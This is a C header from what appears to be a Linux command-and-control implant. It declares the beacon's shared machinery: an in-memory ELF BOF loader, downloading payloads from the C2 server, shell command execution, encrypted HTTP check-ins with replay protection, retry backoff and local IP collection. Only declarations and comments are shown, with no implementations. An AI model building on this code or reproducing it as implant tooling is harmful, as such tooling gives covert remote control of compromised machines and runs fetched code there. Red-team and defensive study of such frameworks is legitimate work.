/*
 * beacon_common.h - Shared beacon infrastructure.
 *
 * This header declares the types, constants, and functions that
 * every beacon variant (v1, v2, v3) uses. By centralizing the
 * BOF loader, HTTP client, crypto, and output capture here, we
 * eliminate ~800 lines of duplication across the three beacons.
 *
 * Each beacon only implements its main loop and variant-specific
 * logic (pull-mode, mesh discovery, experimental features).
 */
#ifndef BEACON_COMMON_H
#define BEACON_COMMON_H

#define _GNU_SOURCE
#include <stddef.h>
#include <stdint.h>
#include <sys/types.h>
#include "config.h"

/* --- Output buffer ---
 * BOF output is captured into a dynamically-sized buffer. The
 * default is 64KB which handles most BOFs. If a BOF produces more
 * output, it is truncated with a marker appended. The operator
 * can increase this via config.json "bof.output_buffer_size". */
#define BSB_OUTPUT_BUFFER_DEFAULT 65536
/* 16 MiB LB2 frame + transport ratchet header (23) + nonce (12) + tag (16). */
#define BSB_HTTP_RESPONSE_MAX (16U * 1024U * 1024U + 64U)
#define BSB_OUTPUT_TRUNCATION_MARKER                                                               \
    "\n[OUTPUT TRUNCATED - increase bof.output_buffer_size in config.json]\n"

/* --- HTTP response wrapper ---
 * https_request now returns a proper struct instead of the
 * broken full+8 pointer trick that leaked memory. */
typedef struct
{
    char *data; /* response body (malloc'd, caller frees) */
    size_t len; /* body length in bytes */
    int status; /* HTTP status code (0 on error) */
} http_response_t;

/* --- Trampoline (for position-independent BOF relocations) --- */
typedef struct
{
    void *addr;
    size_t size;
} Trampoline;

/* --- BOF function signature --- */
typedef void (*bof_func_t)(char *, int);

/* --- Symbol resolver table entry --- */
typedef struct
{
    const char *name;
    void **ptr;
} SymbolResolver;

/* --- Trampoline cache entry --- */
typedef struct
{
    void *original;
    void *trampoline;
} TrampolineCache;

/* --- Global state (defined in beacon_common.c) --- */
extern char *g_beacon_output;

/* Function pointers exposed to BOFs */
extern void *g_printf_ptr;
extern void *g_strlen_ptr;
extern void *g_memcpy_ptr;
extern void *g_memset_ptr;
extern void *g_exit_ptr;
extern void *g_dlsym_ptr;
extern void *g_dlerror_ptr;
extern void *g_dlopen_ptr;
extern void *g_dlclose_ptr;
extern void *g_write_ptr;
extern void *g_mmap_ptr;
extern void *g_munmap_ptr;
extern void *g_BeaconPrintf_ptr;
extern void *g_BeaconOutput_ptr;
extern void *g_socket_ptr;
extern void *g_connect_ptr;
extern void *g_inet_addr_ptr;
extern void *g_htons_ptr;
extern void *g_send_ptr;
extern void *g_recv_ptr;
extern void *g_close_ptr;
extern void *g_getaddrinfo_ptr;
extern void *g_freeaddrinfo_ptr;

/* --- Core functions --- */

/* Initialize the output buffer. Call once at beacon startup.
 * Returns 0 on success, -1 on allocation failure. */
int bsb_output_init(size_t capacity);

/* Free the output buffer. Call at beacon shutdown. */
void bsb_output_cleanup(void);

/* Reset the output buffer for a new BOF execution. */
void bsb_output_reset(void);

/* Beacon API: printf-style output capture (called by BOFs). */
void BeaconPrintf(int type, const char *fmt, ...);

/* Beacon API: raw output capture (called by BOFs). */
void BeaconOutput(int type, const char *data, int len);

/* Trampoline management */
void *create_trampoline(void *target, void *near_hint);
void cleanup_trampolines(void);
void *get_or_create_trampoline(void *target, void *near_hint);

/* HTTP client: performs GET or POST request. Returns a struct
 * with the response body, length, and status code. On error,
 * data is NULL and len is 0. The caller must free(data).
 * Uses config for timeouts, TLS verification, and user-agent. */
http_response_t https_request(const bsb_config_t *cfg, const char *url, const char *method,
                              const char *post_data);
http_response_t https_request_data(const bsb_config_t *cfg, const char *url, const char *method,
                                  const unsigned char *data, size_t data_len);
void bsb_set_lazybeacon_session(const char *session_id);
const char *bsb_lazybeacon_session(void);

/* Base64 encode/decode (OpenSSL BIO-based) */
char *base64_encode(const unsigned char *input, int len);
unsigned char *base64_decode(const char *input, int *len);

/* URL percent-encoding (RFC 3986 unreserved set) */
char *url_encode(const char *in, size_t in_len, size_t *out_len);

/* Secure IV generation: tries RAND_bytes, falls back to getrandom(2).
 * Returns 1 on success, 0 on failure (fail-closed). */
int bsb_generate_secure_iv(unsigned char *iv_out);

/* AES-256-CFB encrypt/decrypt (standalone, no OpenSSL dependency) */
unsigned char *aes256_cfb_encrypt(const unsigned char *key, const unsigned char *iv,
                                  const unsigned char *plaintext, size_t len, int *out_len);
unsigned char *aes256_cfb_decrypt(const unsigned char *key, const unsigned char *iv,
                                  const unsigned char *ciphertext, size_t len, int *out_len);

/* Replay-protected encryption: prepends counter (8 bytes LE) and timestamp (8 bytes LE)
 * to plaintext before AES-CFB encryption. Returns malloc'd buffer with IV + ciphertext.
 * Caller must free the returned buffer. */
unsigned char *aes256_cfb_encrypt_replay(const unsigned char *key, const unsigned char *iv,
                                         const unsigned char *plaintext, size_t len,
                                         uint64_t counter, uint64_t timestamp,
                                         int *out_len);

/* Replay-protected decryption: decrypts ciphertext, extracts counter and timestamp.
 * Returns malloc'd plaintext (without counter/timestamp), sets *out_counter and *out_timestamp.
 * Returns NULL on decryption failure. */
unsigned char *aes256_cfb_decrypt_replay(const unsigned char *key, const unsigned char *iv,
                                         const unsigned char *ciphertext, size_t len,
                                         uint64_t *out_counter, uint64_t *out_timestamp,
                                         int *out_len);

/* Execute a shell command and capture output. Returns malloc'd
 * buffer (caller frees). On error, returns NULL. */
char *exec_cmd(const char *cmd, int *out_len);

/* ELF BOF loader. Loads a position-independent ELF object into
 * memory, resolves symbols, applies relocations, and calls the
 * entry function in a forked child process for crash isolation.
 * Returns 0 on success, -1 on error. BOF output is captured
 * into g_beacon_output. */
int RunELF(const char *functionname, unsigned char *elf_data, uint32_t filesize,
           unsigned char *argumentdata, int argumentSize);

/* Download a BOF from the C2 server. Returns malloc'd buffer
 * (caller frees). On error, sets *out_size to 0 and returns NULL. */
unsigned char *download_bof(const bsb_config_t *cfg, const char *url, size_t *out_size);

/* Execute a BOF and capture its output. Returns malloc'd string
 * (caller frees). On error or empty output, returns strdup(""). */
char *run_bof_and_capture(unsigned char *elf_data, uint32_t filesize, char *args, int arglen,
                          int *out_len);

/* Get local IP addresses as a comma-separated string. Returns
 * malloc'd buffer (caller frees). Falls back to "127.0.0.1". */
char *get_local_ips(void);

/* Exponential backoff state. Initialize once, call bsb_backoff_next()
 * to get the next sleep duration. Automatically resets on success. */
typedef struct
{
    int current_seconds;
    int base_seconds;
    int max_seconds;
} bsb_backoff_t;

void bsb_backoff_init(bsb_backoff_t *bo, int base, int max);
int bsb_backoff_next(bsb_backoff_t *bo);

/* Command-id envelope ("LZID:<id>:<command>") and bounded execution
 * memory. The C2 only wraps commands for beacons that echoed cmd_id in
 * a report, so legacy deployments keep receiving plain commands. */
#define BSB_CMD_ID_MAX 64
#define BSB_CMD_ID_MEMORY 16

/* Return the command to execute as a newly allocated string: the inner
 * text of an envelope, or a copy of plaintext. *cmd_id receives the
 * envelope id (newly allocated) or NULL. */
char *bsb_command_unwrap(const char *plaintext, char **cmd_id);

/* Whether this id was already executed by this process. */
int bsb_command_id_seen(const char *cmd_id);

/* Remember one executed id (ring buffer of BSB_CMD_ID_MEMORY). */
void bsb_command_id_remember(const char *cmd_id);
void bsb_backoff_reset(bsb_backoff_t *bo);

#endif /* BEACON_COMMON_H */
